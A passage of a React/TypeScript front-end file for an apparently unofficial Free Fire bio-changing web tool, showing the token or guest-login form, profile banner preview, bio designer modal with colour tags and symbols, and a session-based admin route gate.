                initial={{ opacity: 0, scale: 0.95 }}
                animate={{ opacity: 1, scale: 1 }}
                className="bg-surface border border-border rounded-3xl p-8 shadow-sm"
              >
                <div className="flex flex-col items-center text-center mb-8">
                  <div className="w-14 h-14 rounded-full bg-green-50 dark:bg-green-500/10 flex items-center justify-center mb-4">
                    <CheckCircle2 className="w-7 h-7 text-green-600" />
                  </div>
                  <h3 className="text-xl font-bold text-text-main tracking-tight">Sync Successful</h3>
                  <p className="text-text-muted text-sm font-medium mt-1">Signature has been updated in the cloud cluster.</p>
                </div>

                {/* FreeFire Avatar & Banner Composite Image - Clean banner without UID overlay */}
                {result.account_info?.account_id && (
                  <div className="mb-6 overflow-hidden rounded-2xl border border-border shadow-md bg-black/40">
                    <img
                      src={result.account_info.profile_image_url || `/api/profile-image?uid=${result.account_info.account_id}&region=${result.account_info.region || region}`}
                      alt="Player Profile Banner"
                      className="w-full h-auto object-cover rounded-2xl"
                      referrerPolicy="no-referrer"
                      onError={(e) => {
                        const target = e.currentTarget;
                        if (!target.dataset.triedFallback && result.account_info?.account_id) {
                          target.dataset.triedFallback = "true";
                          target.src = `/api/profile-image?uid=${result.account_info.account_id}&region=${result.account_info.region || region}&t=${Date.now()}`;
                        }
                      }}
                    />
                  </div>
                )}

                {/* Previous Bio - Displayed ON TOP as requested */}
                <div className="space-y-2 mb-5">
                  <div className="flex items-center justify-between px-1">
                    <div className="flex items-center gap-2">
                      <span className="w-2.5 h-2.5 rounded-full bg-amber-500 shadow-sm" />
                      <span className="text-[11px] font-bold text-text-muted uppercase tracking-wider">
                        Previous Bio
                      </span>
                    </div>
                    {result.account_info?.previous_bio ? (
                      <button
                        type="button"
                        onClick={() => {
                          navigator.clipboard.writeText(result.account_info?.previous_bio || '');
                          setCopyStatus('copied_prev');
                          setTimeout(() => setCopyStatus(null), 2000);
                        }}
                        className="flex items-center gap-1 text-[10px] font-semibold text-text-muted hover:text-brand transition-colors cursor-pointer"
                      >
                        {copyStatus === 'copied_prev' ? (
                          <>
                            <Check className="w-3 h-3 text-green-500" />
                            <span className="text-green-500 font-bold">Copied</span>
                          </>
                        ) : (
                          <>
                            <Copy className="w-3 h-3" />
                            <span>Copy</span>
                          </>
                        )}
                      </button>
                    ) : null}
                  </div>
                  <BioPreview 
                    text={result.account_info?.previous_bio || '(No previous bio found / Empty)'} 
                    className="bg-bg/60 border-border/80" 
                  />
                </div>

                {/* New Bio - Displayed BELOW as requested */}
                <div className="space-y-2 mb-8">
                  <div className="flex items-center justify-between px-1">
                    <div className="flex items-center gap-2">
                      <span className="w-2.5 h-2.5 rounded-full bg-emerald-500 shadow-sm" />
                      <span className="text-[11px] font-bold text-text-muted uppercase tracking-wider">
                        New Bio
                      </span>
                    </div>
                    <button
                      type="button"
                      onClick={() => {
                        navigator.clipboard.writeText(result.account_info?.bio || '');
                        setCopyStatus('copied_new');
                        setTimeout(() => setCopyStatus(null), 2000);
                      }}
                      className="flex items-center gap-1 text-[10px] font-semibold text-text-muted hover:text-brand transition-colors cursor-pointer"
                    >
                      {copyStatus === 'copied_new' ? (
                        <>
                          <Check className="w-3 h-3 text-green-500" />
                          <span className="text-green-500 font-bold">Copied</span>
                        </>
                      ) : (
                        <>
                          <Copy className="w-3 h-3" />
                          <span>Copy</span>
                        </>
                      )}
                    </button>
                  </div>
                  <BioPreview 
                    text={result.account_info?.bio || ''} 
                    className="bg-surface border-brand/40 ring-2 ring-brand/10 shadow-sm" 
                  />
                </div>

                <button
                  onClick={() => setResult(null)}
                  className="w-full py-3.5 bg-text-main hover:bg-text-main/90 text-bg text-xs font-bold rounded-xl transition-all shadow-md active:scale-[0.98] flex items-center justify-center gap-2 uppercase tracking-widest overflow-hidden group"
                >
                  <motion.div
                    animate={{ x: [0, 4, 0] }}
                    transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
                  >
                    <ChevronsRight className="w-4 h-4" />
                  </motion.div>
                  <RefreshCw className="w-3.5 h-3.5" />
                  <span>Return to Panel</span>
                  <motion.div
                    animate={{ x: [0, -4, 0] }}
                    transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
                  >
                    <ChevronsLeft className="w-4 h-4" />
                  </motion.div>
                </button>
              </motion.div>
            ) : (
              <motion.div
                key="form"
                initial={{ opacity: 0, y: 10 }}
                animate={{ opacity: 1, y: 0 }}
                className="bg-surface border border-border rounded-3xl shadow-sm overflow-hidden"
              >
                <form onSubmit={handleSubmit} className="p-8 md:p-10 space-y-10">
                  {/* Step 1: Auth */}
                  <div className="space-y-4">
                    <div className="flex items-center gap-2 mb-2">
                      <div className="w-6 h-6 rounded-md bg-text-main text-bg flex items-center justify-center text-[10px] font-black">01</div>
                      <h4 className="text-[12px] font-black uppercase tracking-widest text-text-main">
                        Select Platform & Login Method
                      </h4>
                    </div>

                    {/* All Login Provider Buttons in one single horizontal row: Google, Facebook, Apple, X, VK, Guest */}
                    <div className="grid grid-cols-6 gap-2 sm:gap-2.5">
                      {OAUTH_PROVIDERS.map((provider) => {
                        const Icon = provider.icon;
                        const isSelected = authMethod === 'oauth' && selectedPlatform === provider.id;
                        return (
                          <button
                            key={provider.id}
                            type="button"
                            title={provider.name}
                            onClick={() => {
                              setAuthMethod('oauth');
                              handleOpenOAuth(provider.id as any);
                            }}
                            className={`h-11 sm:h-13 w-full rounded-2xl flex items-center justify-center transition-all border active:scale-95 group ${
                              isSelected 
                                ? 'bg-surface border-brand shadow-sm ring-1 ring-brand/30 text-text-main' 
                                : 'bg-bg/90 hover:bg-surface border-border/80 hover:border-border text-text-muted hover:text-text-main'
                            }`}
                          >
                            <Icon className={`w-5 h-5 sm:w-6 sm:h-6 transition-transform group-hover:scale-110 ${provider.id === 'Apple' ? 'text-text-main' : ''}`} />
                          </button>
                        );
                      })}

                      {/* Guest Login Icon in the same series */}
                      <button
                        type="button"
                        title="Guest Login"
                        onClick={() => setAuthMethod('uid_pw')}
                        className={`h-11 sm:h-13 w-full rounded-2xl flex items-center justify-center transition-all border active:scale-95 group ${
                          authMethod === 'uid_pw'
                            ? 'bg-surface border-brand shadow-sm ring-1 ring-brand/30 text-text-main' 
                            : 'bg-bg/90 hover:bg-surface border-border/80 hover:border-border text-text-muted hover:text-text-main'
                        }`}
                      >
                        <GuestIcon className="w-5 h-5 sm:w-6 sm:h-6 transition-transform group-hover:scale-110" />
                      </button>
                    </div>

                    {authMethod === 'oauth' ? (
                      <div className="p-5 bg-bg rounded-2xl border border-border space-y-3.5">
                        <div className="space-y-2">
                          {/* Supported token types chips */}
                          <div className="flex items-center justify-between">
                            <div className="flex items-center gap-2 flex-wrap">
                              <span className="text-[11px] font-bold text-text-muted">Supported:</span>
                              <span className="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-full text-[10px] font-bold bg-brand/10 text-brand border border-brand/20">
                                <span className="w-1.5 h-1.5 rounded-full bg-brand" />
                                Eat Token
                              </span>
                              <span className="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-full text-[10px] font-bold bg-blue-500/10 text-blue-500 dark:text-blue-400 border border-blue-500/20">
                                <span className="w-1.5 h-1.5 rounded-full bg-blue-500" />
                                Access Token
                              </span>
                            </div>
                          </div>

                          <div className="relative">
                            <input
                              ref={oauthInputRef}
                              type="text"
                              value={oauthInput}
                              onChange={(e) => handleOauthInputChange(e.target.value)}
                              onPaste={(e) => {
                                const text = e.clipboardData.getData('text');
                                if (text) {
                                  e.preventDefault();
                                  handleOauthInputChange(text);
                                }
                              }}
                              placeholder="Paste Token or Link"
                              className="w-full bg-surface border border-border rounded-xl px-4 py-3.5 pr-10 text-xs font-mono focus:outline-none focus:border-brand transition-all shadow-sm text-text-main"
                            />
                            {oauthInput && (
                              <div className="absolute right-2.5 top-1/2 -translate-y-1/2 flex items-center">
                                <button
                                  type="button"
                                  onClick={() => {
                                    setOauthInput('');
                                    setDetectedTokenType(null);
                                    setPasteNotice(null);
                                    oauthInputRef.current?.focus();
                                  }}
                                  title="Clear input"
                                  className="p-1.5 hover:bg-bg rounded-lg text-text-muted hover:text-text-main transition-all"
                                >
                                  <X className="w-3.5 h-3.5" />
                                </button>
                              </div>
                            )}
                          </div>
                        </div>

                        {/* Live token capture feedback */}
                        {(parsedAuth.type || (pasteNotice && pasteNotice.type === 'success')) && (
                          <motion.div
                            initial={{ opacity: 0, y: -4 }}
                            animate={{ opacity: 1, y: 0 }}
                            className="flex items-center gap-2 text-[11px] font-bold px-3 py-2 rounded-xl border bg-emerald-500/10 border-emerald-500/20 text-emerald-600 dark:text-emerald-400"
                          >
                            <CheckCircle2 className="w-3.5 h-3.5 shrink-0 text-emerald-500" />
                            <span>Token successfully</span>
                          </motion.div>
                        )}

                        {pasteNotice && pasteNotice.type !== 'success' && (
                          <motion.div
                            initial={{ opacity: 0, y: -4 }}
                            animate={{ opacity: 1, y: 0 }}
                            className="flex items-start gap-2 text-[11px] p-2.5 rounded-xl border bg-amber-50 dark:bg-amber-500/10 border-amber-200 dark:border-amber-500/20 text-amber-700 dark:text-amber-400"
                          >
                            <Info className="w-3.5 h-3.5 shrink-0 mt-0.5" />
                            <span className="leading-snug">{pasteNotice.text}</span>
                          </motion.div>
                        )}
                      </div>
                    ) : (
                      <div className="p-6 bg-bg rounded-2xl border border-dotted border-border">
                        <div className="grid grid-cols-1 md:grid-cols-2 gap-4">
                          <input
                            type="text"
                            value={uid}
                            onChange={(e) => setUid(e.target.value)}
                            placeholder="Guest UID"
                            className="w-full bg-surface border border-border rounded-xl px-4 py-3.5 text-sm font-medium focus:outline-none focus:border-brand transition-all shadow-sm"
                            required={authMethod === 'uid_pw'}
                          />
                          <input
                            type="password"
                            value={password}
                            onChange={(e) => setPassword(e.target.value)}
                            placeholder="Password"
                            className="w-full bg-surface border border-border rounded-xl px-4 py-3.5 text-sm focus:outline-none focus:border-brand transition-all shadow-sm"
                            required={authMethod === 'uid_pw'}
                          />
                        </div>
                      </div>
                    )}
                  </div>

                  {/* Live Player Profile Banner & Avatar Preview Card */}
                  <AnimatePresence>
                    {(playerProfile?.loading || playerProfile?.profileImageUrl || playerProfile?.error) && (
                      <motion.div
                        initial={{ opacity: 0, y: 10 }}
                        animate={{ opacity: 1, y: 0 }}
                        exit={{ opacity: 0, y: -10 }}
                        className="p-5 bg-surface-elevated rounded-2xl border border-border shadow-sm space-y-3.5"
                      >
                        {playerProfile.loading && (
                          <div className="flex items-center gap-2">
                            <Loader2 className="w-3.5 h-3.5 text-brand animate-spin" />
                            <span className="text-[11px] font-medium text-text-muted">Loading profile...</span>
                          </div>
                        )}

                        {playerProfile.loading && !playerProfile.profileImageUrl ? (
                          <div className="h-36 sm:h-44 bg-bg/80 border border-border/80 rounded-xl flex flex-col items-center justify-center gap-2 text-center p-4">
                            <Loader2 className="w-7 h-7 text-brand animate-spin" />
                            <p className="text-xs font-bold text-text-main">Generating JWT & decoding player profile...</p>
                            <p className="text-[10px] text-text-muted">Fetching banner & avatar using Account ID and Region</p>
                          </div>
                        ) : playerProfile.profileImageUrl ? (
                          <div className="space-y-3">
                            <div className="relative overflow-hidden rounded-xl border border-border bg-black/40 shadow-inner group">
                              <img
                                src={playerProfile.profileImageUrl}
                                alt={`Player Profile ${playerProfile.accountId || ''}`}
                                className="w-full h-auto object-cover rounded-xl transition-transform duration-300 group-hover:scale-[1.01]"
                                referrerPolicy="no-referrer"
                                onError={(e) => {
                                  const target = e.currentTarget;
                                  if (!target.dataset.triedFallback && playerProfile.accountId) {
                                    target.dataset.triedFallback = "true";
                                    target.src = `/api/profile-image?uid=${playerProfile.accountId}&region=${playerProfile.region || region}&t=${Date.now()}`;
                                  }
                                }}
                              />
                            </div>

                            <div className="flex flex-wrap items-center justify-between gap-2 text-[11px] pt-1">
                              <div className="flex items-center gap-2 flex-wrap">
                                {playerProfile.region && (
                                  <span className="font-mono text-[11px] text-text-main font-bold bg-bg px-2.5 py-1 rounded-lg border border-border flex items-center gap-1.5">
                                    <span className="text-text-muted font-sans font-normal">Region:</span>
                                    <span className="uppercase">{playerProfile.region}</span>
                                  </span>
                                )}
                                {playerProfile.accountId && (
                                  <span className="font-mono text-[11px] text-text-main font-bold bg-bg px-2.5 py-1 rounded-lg border border-border flex items-center gap-1.5">
                                    <span className="text-text-muted font-sans font-normal">UID:</span>
                                    {playerProfile.accountId}
                                    <button
                                      type="button"
                                      onClick={() => {
                                        navigator.clipboard.writeText(playerProfile.accountId!);
                                        setPasteNotice({ type: 'success', text: 'UID copied to clipboard!' });
                                        setTimeout(() => setPasteNotice(null), 2000);
                                      }}
                                      title="Copy UID"
                                      className="p-0.5 hover:text-brand"
                                    >
                                      <Copy className="w-3 h-3" />
                                    </button>
                                  </span>
                                )}
                              </div>
                            </div>
                          </div>
                        ) : null}

                        {playerProfile.error && (
                          <div className={`p-3 rounded-xl flex items-start gap-2.5 text-xs ${
                            playerProfile.error.includes('banned') || playerProfile.error.includes('Blacklist') || playerProfile.error.includes('suspended')
                              ? 'bg-rose-500/10 border border-rose-500/20 text-rose-600 dark:text-rose-400'
                              : 'bg-amber-50 dark:bg-amber-500/10 border border-amber-200 dark:border-amber-500/20 text-amber-700 dark:text-amber-400'
                          }`}>
                            <AlertCircle className="w-4 h-4 mt-0.5 shrink-0" />
                            <div className="whitespace-pre-line leading-relaxed font-medium">
                              {playerProfile.error}
                            </div>
                          </div>
                        )}
                      </motion.div>
                    )}
                  </AnimatePresence>

                {/* Step 2: Signature */}
                  <div className="space-y-4">
                    <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3 mb-2">
                      <div className="flex items-center gap-2">
                        <div className="w-6 h-6 rounded-md bg-text-main text-bg flex items-center justify-center text-[10px] font-black">02</div>
                        <h4 className="text-[12px] font-black uppercase tracking-widest text-text-main">Signature Config</h4>
                      </div>
                      <div className="flex items-center gap-2">
                        {/* Auto-detected Server Indicator */}
                        <div 
                          className="flex items-center gap-1.5 px-2.5 py-1 rounded-lg bg-bg border border-border text-[10px] font-bold text-text-muted select-none"
                          title="Server automatically detected from account token"
                        >
                          <span className="text-[9px] text-text-muted uppercase tracking-wider">Server:</span>
                          <span className="text-text-main flex items-center gap-1 font-bold">
                            <span>{config.regions.find(r => r.code.toUpperCase() === (playerProfile?.region || region).toUpperCase())?.flag || '🌐'}</span>
                            <span className="uppercase">{playerProfile?.region || region}</span>
                          </span>
                          <span className="px-1.5 py-0.2 rounded text-[8px] font-black uppercase bg-emerald-500/10 text-emerald-600 dark:text-emerald-400 border border-emerald-500/20">
                            Auto
                          </span>
                        </div>

                        {/* Major Type Selector (Shown if region supports both) */}
                        {(config.regionMajorUrls[playerProfile?.region || region] || []).length > 1 && (
                          <div className="flex items-center gap-1">
                            {(config.regionMajorUrls[playerProfile?.region || region] || []).map((type) => (
                              <button
                                key={type}
                                type="button"
                                onClick={() => setSelectedMajorType(type)}
                                className={`px-2 py-1.5 text-[9px] font-black uppercase rounded-lg border transition-all ${
                                  selectedMajorType === type 
                                  ? 'bg-brand/10 border-brand/40 text-brand' 
                                  : 'bg-bg border-border/50 text-text-muted hover:border-brand/30'
                                }`}
                              >
                                {type === 'type1' ? 'T1' : 'T2'}
                              </button>
                            ))}
                          </div>
                        )}

                        <div className={`px-2 py-1.5 rounded-lg border text-[10px] font-black uppercase tracking-tighter transition-all ${
                          isOverLimit 
                            ? 'bg-red-50 dark:bg-red-500/10 border-red-100 dark:border-red-500/20 text-red-600' 
                            : 'bg-bg border-border text-text-muted'
                        }`}>
                          {charCount} / 263
                        </div>
                      </div>
                    </div>

                    <div className="space-y-4">
                      <textarea
                        value={bio}
                        onChange={(e) => setBio(e.target.value)}
                        maxLength={263}
                        placeholder="Type your signature here... (Use color tags like [00ff00] or [b] for bold)"
                        className="w-full h-36 bg-bg border border-border rounded-2xl px-5 py-4 text-sm focus:outline-none focus:border-brand transition-all resize-none shadow-inner text-text-main"
                        required
                      />
                    </div>
                  </div>

                  {/* Step 3: Preview */}
                  <div className="space-y-4">
                    <div className="flex items-center justify-between mb-4">
                      <div className="flex items-center gap-2">
                        <div className="w-6 h-6 rounded bg-text-main text-bg flex items-center justify-center text-xs font-bold">3</div>
                        <h4 className="text-sm font-bold uppercase tracking-wider text-text-main">Live Preview</h4>
                      </div>
                      <button 
                        type="button"
                        onClick={() => setShowDesigner(true)}
                        className="flex items-center gap-1.5 px-4 py-2 rounded-lg bg-brand hover:bg-brand/90 text-white text-[10px] font-bold transition-all shadow-lg shadow-brand/20 active:scale-95 group overflow-hidden"
                      >
                        <motion.div
                          animate={{ x: [0, 3, 0] }}
                          transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
                        >
                          <ChevronsRight className="w-3.5 h-3.5" />
                        </motion.div>
                        <Zap className="w-3 h-3 text-white group-hover:animate-pulse" />
                        <span>BIO DESIGNER</span>
                        <motion.div
                          animate={{ x: [0, -3, 0] }}
                          transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
                        >
                          <ChevronsLeft className="w-3.5 h-3.5" />
                        </motion.div>
                      </button>
                    </div>
                    <BioPreview text={bio} className="bg-bg border-border" />

                    <button
                      type="submit"
                      disabled={loading || isOverLimit}
                      className="w-full py-4 bg-brand hover:opacity-90 disabled:opacity-50 text-white font-black uppercase tracking-[0.25em] rounded-xl shadow-xl shadow-brand/20 hover:scale-[1.01] active:scale-[0.98] transition-all flex items-center justify-center gap-4 group cursor-pointer overflow-hidden"
                    >
                      {loading ? (
                        <div className="flex items-center justify-center gap-3">
                          <Loader2 className="w-5 h-5 animate-spin text-white" />
                          <span className="text-sm font-bold tracking-wider">
                            Processing &amp; Syncing ({loadingCountdown}s)...
                          </span>
                        </div>
                      ) : (
                        <>
                          <motion.div
                            animate={{ x: [0, 5, 0] }}
                            transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
                            className="flex items-center gap-1"
                          >
                            <ChevronsRight className="w-5 h-5 text-white" />
                          </motion.div>
                          <span className="relative drop-shadow-[0_2px_4px_rgba(0,0,0,0.2)]">Submit</span>
                          <motion.div
                            animate={{ x: [0, -5, 0] }}
                            transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
                            className="flex items-center gap-1"
                          >
                            <ChevronsLeft className="w-5 h-5 text-white" />
                          </motion.div>
                        </>
                      )}
                    </button>

                    {/* 5-Second Active Sync State */}
                    {loading && (
                      <motion.div
                        initial={{ opacity: 0, y: 6 }}
                        animate={{ opacity: 1, y: 0 }}
                        className="p-4 bg-bg border border-brand/20 rounded-2xl flex flex-col gap-2.5 shadow-sm"
                      >
                        <div className="flex items-center justify-between text-xs">
                          <div className="flex items-center gap-2">
                            <Loader2 className="w-4 h-4 text-brand animate-spin" />
                            <span className="font-semibold text-text-main">
                              {loadingCountdown > 2 
                                ? 'Fetching previous bio signature...' 
                                : 'Applying new bio & syncing with servers...'}
                            </span>
                          </div>
                          <span className="font-mono font-bold text-brand">{loadingCountdown}s</span>
                        </div>
                        <div className="w-full bg-border rounded-full h-1.5 overflow-hidden">
                          <motion.div 
                            className="bg-brand h-full rounded-full"
                            initial={{ width: "0%" }}
                            animate={{ width: `${((6 - loadingCountdown) / 5) * 100}%` }}
                            transition={{ ease: "linear", duration: 0.9 }}
                          />
                        </div>
                      </motion.div>
                    )}
                  </div>

                  {/* Error Messaging */}
                  {result && !result.success && (
                    <motion.div
                      initial={{ opacity: 0, y: 10 }}
                      animate={{ opacity: 1, y: 0 }}
                      className="p-4 bg-red-50 dark:bg-red-500/10 border border-red-200 dark:border-red-500/20 rounded-xl flex items-start gap-3"
                    >
                      <AlertCircle className="w-5 h-5 text-red-500 mt-0.5 shrink-0" />
                      <div>
                        <p className="text-[10px] font-bold text-red-500 uppercase mb-1">Execution Interrupted</p>
                        <p className="text-xs font-bold text-red-800 dark:text-red-300 leading-snug whitespace-pre-line">{result.message}</p>
                      </div>
                    </motion.div>
                  )}

                </form>
              </motion.div>
            )}

            {/* Designer Tool Modal */}
            <AnimatePresence>
              {showDesigner && (
                <div className="fixed inset-0 z-[100] flex items-center justify-center p-4">
                  <motion.div 
                    initial={{ opacity: 0 }}
                    animate={{ opacity: 1 }}
                    exit={{ opacity: 0 }}
                    onClick={() => setShowDesigner(false)}
                    className="absolute inset-0 bg-bg/80 backdrop-blur-xl"
                  />
                  
                  <motion.div 
                    initial={{ opacity: 0, scale: 0.95, y: 20 }}
                    animate={{ opacity: 1, scale: 1, y: 0 }}
                    exit={{ opacity: 0, scale: 0.95, y: 20 }}
                    className="relative w-full max-w-4xl bg-surface border border-border rounded-3xl shadow-2xl overflow-hidden flex flex-col max-h-[90vh]"
                  >
                    {/* Header */}
                    <div className="px-6 py-4 border-b border-border flex items-center justify-between bg-surface-elevated">
                      <div className="flex items-center gap-3">
                        <div className="w-10 h-10 rounded-xl bg-brand/10 flex items-center justify-center text-brand">
                          <Wand2 className="w-5 h-5" />
                        </div>
                        <div>
                          <h3 className="text-sm font-bold text-text-main flex items-center gap-2">
                            Bio Designer DashBoard
                          </h3>
                          <p className="text-[10px] text-text-muted">Design awesome FreeFire bios with style and colors</p>
                        </div>
                      </div>
                      <button 
                        onClick={() => setShowDesigner(false)}
                        className="w-10 h-10 rounded-full hover:bg-bg-elevated flex items-center justify-center transition-all text-text-muted hover:text-text-main"
                      >
                        <X className="w-5 h-5" />
                      </button>
                    </div>

                    <div className="flex-1 overflow-y-auto p-6 grid grid-cols-1 lg:grid-cols-[1.2fr_1fr] gap-8">
                      {/* Left Side: Controls */}
                      <div className="space-y-8">
                        {/* Text Styles */}
                        <section className="space-y-3">
                          <h4 className="text-[10px] font-bold uppercase tracking-widest text-text-muted flex items-center gap-2">
                            <Type className="w-3 h-3" /> Text Styles
                          </h4>
                          <div className="grid grid-cols-2 sm:grid-cols-3 gap-2">
                            {[
                              { id: "[b]", label: "Bold", icon: Bold },
                              { id: "[i]", label: "Italic", icon: Italic },
                              { id: "[u]", label: "Underline", icon: Underline },
                              { id: "[s]", label: "Strike", icon: Strikethrough },
                            ].map((btn) => (
                              <button 
                                key={btn.id}
                                onClick={() => setBio(prev => prev + btn.id)}
                                className="flex items-center gap-2 px-3 py-2 rounded-lg bg-bg border border-border hover:bg-brand/10 hover:border-brand transition-all text-sm"
                              >
                                <btn.icon className="w-4 h-4" />
                                <span>{btn.label}</span>
                              </button>
                            ))}
                          </div>
                        </section>

                        {/* Quick Colors */}
                        <section className="space-y-3">
                          <div className="flex items-center justify-between">
                            <h4 className="text-[10px] font-bold uppercase tracking-widest text-text-muted flex items-center gap-2">
                              <Palette className="w-3 h-3" /> Color Palette
                            </h4>
                            <button 
                              type="button"
                              onClick={() => setShowAllColors(!showAllColors)}
                              className="text-[10px] font-bold text-brand hover:underline flex items-center gap-1"
                            >
                              {showAllColors ? 'Less' : 'More'}
                              <ChevronDown className={`w-3 h-3 transition-transform duration-300 ${showAllColors ? 'rotate-180' : ''}`} />
                            </button>
                          </div>
                          <div className="grid grid-cols-5 sm:grid-cols-10 gap-2">
                            {memoizedColors.slice(0, showAllColors ? undefined : 10).map(color => (
                              <button 
                                key={color.code}
                                onClick={() => setBio(prev => prev + color.code)}
                                className="w-full aspect-square rounded-lg border border-border hover:scale-110 transition-all shadow-sm"
                                style={{ backgroundColor: color.c }}
                              />
                            ))}
                          </div>
                        </section>

                        {/* Special Symbols */}
                        <section className="space-y-3">
                          <div className="flex items-center justify-between">
                            <h4 className="text-[10px] font-bold uppercase tracking-widest text-text-muted flex items-center gap-2">
                              <Sparkles className="w-3 h-3" /> Symbols
                            </h4>
                            <button 
                              type="button"
                              onClick={() => setShowAllSymbols(!showAllSymbols)}
                              className="text-[10px] font-bold text-brand hover:underline flex items-center gap-1"
                            >
                              {showAllSymbols ? 'Less' : 'More'}
                              <ChevronDown className={`w-3 h-3 transition-transform duration-300 ${showAllSymbols ? 'rotate-180' : ''}`} />
                            </button>
                          </div>
                          <div className="flex flex-wrap gap-2">
                            {memoizedSymbols.slice(0, showAllSymbols ? undefined : 12).map((symbol, i) => (
                              <button 
                                key={`${symbol}-${i}`}
                                type="button"
                                onClick={() => setBio(prev => prev + symbol)}
                                className="w-10 h-10 rounded-lg bg-bg border border-border hover:bg-brand/10 hover:border-brand transition-all flex items-center justify-center text-lg leading-none"
                              >
                                {symbol}
                              </button>
                            ))}
                          </div>
                        </section>
                      </div>

                      {/* Right Side: Editor & Preview */}
                      <div className="space-y-8 lg:border-l lg:border-border lg:pl-8">
                        <div className="space-y-3">
                          <h4 className="text-[10px] font-bold uppercase tracking-widest text-text-muted flex items-center gap-2">
                            <Terminal className="w-3 h-3" /> Editor
                          </h4>
                          <textarea 
                            value={bio}
                            onChange={(e) => setBio(e.target.value)}
                            className="w-full h-48 bg-bg border border-border rounded-xl p-4 text-sm focus:outline-none focus:border-brand transition-all resize-none shadow-inner"
                            placeholder="Type your bio... Click tools to add styles!"
                          />
                          <div className="flex justify-between items-center text-[10px]">
                            <span className={charCount > 263 ? 'text-red-500 font-bold' : 'text-text-muted'}>
                              {charCount}/263 Characters
                            </span>
                            <button 
                              onClick={() => setBio('')}
                              className="text-red-500 hover:underline font-bold"
                            >
                              Clear All
                            </button>
                          </div>
                        </div>

                        <div className="space-y-3">
                          <h4 className="text-[10px] font-bold uppercase tracking-widest text-text-muted flex items-center gap-2">
                            <Eye className="w-3 h-3" /> Preview
                          </h4>
                          <BioPreview text={bio} className="bg-bg border-border" />
                        </div>

                        <button 
                          onClick={() => setShowDesigner(false)}
                          className="w-full py-4 bg-brand text-white font-black uppercase tracking-[0.3em] rounded-xl shadow-xl shadow-brand/20 hover:scale-[1.02] active:scale-[0.98] transition-all flex items-center justify-center gap-6 group"
                        >
                          <div className="flex -space-x-3 items-center">
                            <ChevronRight className="w-5 h-5 opacity-20 group-hover:opacity-100 group-hover:translate-x-1 transition-all duration-300" />
                            <ChevronRight className="w-5 h-5 opacity-50 group-hover:opacity-100 group-hover:translate-x-1 transition-all duration-500" />
                            <ChevronRight className="w-5 h-5 group-hover:translate-x-1 transition-all duration-700" />
                          </div>
                          <span className="relative drop-shadow-[0_2px_4px_rgba(0,0,0,0.2)]">ENTER</span>
                          <div className="flex -space-x-3 items-center">
                            <ChevronLeft className="w-5 h-5 group-hover:-translate-x-1 transition-all duration-700" />
                            <ChevronLeft className="w-5 h-5 opacity-50 group-hover:opacity-100 group-hover:-translate-x-1 transition-all duration-500" />
                            <ChevronLeft className="w-5 h-5 opacity-20 group-hover:opacity-100 group-hover:-translate-x-1 transition-all duration-300" />
                          </div>
                        </button>
                      </div>
                    </div>
                  </motion.div>
                </div>
              )}
            </AnimatePresence>
          </AnimatePresence>
        </div>

        <footer className="mt-12 flex flex-col items-center gap-4">
          <div className="flex flex-col items-center gap-1">
            <p className="text-[10px] font-bold text-text-muted uppercase tracking-widest flex items-center gap-2">
              <span className="w-1.5 h-1.5 rounded-full bg-green-500 animate-pulse" />
              {liveVisitors.toLocaleString()} Live
              <span className="w-1 h-1 rounded-full bg-border" />
              {(totalVisits ?? 1).toLocaleString()} Visits
            </p>
          </div>

          <p className="text-[11px] font-black text-text-muted/60 uppercase tracking-[0.25em]">
            Developer By xkufa
          </p>

          <div className="flex items-center gap-3">
            <button
              onClick={() => setIsAboutOpen(true)}
              className="text-xs font-semibold text-text-muted hover:text-brand flex items-center gap-2 transition-colors cursor-pointer py-1.5 px-4 rounded-full hover:bg-surface border border-transparent hover:border-border shadow-xs group overflow-hidden"
            >
              <motion.div
                animate={{ x: [0, 3, 0] }}
                transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
              >
                <ChevronsRight className="w-3.5 h-3.5 text-brand" />
              </motion.div>
              <span>About &amp; Supported Servers</span>
              <motion.div
                animate={{ x: [0, -3, 0] }}
                transition={{ repeat: Infinity, duration: 1.5, ease: "easeInOut" }}
              >
                <ChevronsLeft className="w-3.5 h-3.5 text-brand" />
              </motion.div>
            </button>
          </div>
        </footer>
      </main>

      {/* About Modal */}
      <AboutModal
        isOpen={isAboutOpen}
        onClose={() => setIsAboutOpen(false)}
        config={config}
      />
    </div>
  );
}

function AdminGate() {
  const [isLoggedIn, setIsLoggedIn] = useState(() => {
    return sessionStorage.getItem('admin_auth') === 'true' && Boolean(sessionStorage.getItem('admin_token'));
  });

  const handleLogin = (token?: string) => {
    if (token) {
      sessionStorage.setItem('admin_token', token);
    }
    sessionStorage.setItem('admin_auth', 'true');
    setIsLoggedIn(true);
  };

  const handleLogout = () => {
    sessionStorage.removeItem('admin_auth');
    sessionStorage.removeItem('admin_token');
    setIsLoggedIn(false);
  };

  if (!isLoggedIn) return <AdminLogin onLogin={handleLogin} />;
  return <AdminDashboard onLogout={handleLogout} />;
}

export default function App() {
  return (
    <ConfigProvider>
      <Router>
        <Routes>
          <Route path="/" element={<MainAppContent />} />
          <Route path="/admin" element={<AdminGate />} />
          <Route path="/admin/fuck" element={<AdminGate />} />
        </Routes>
      </Router>
    </ConfigProvider>
  );
}
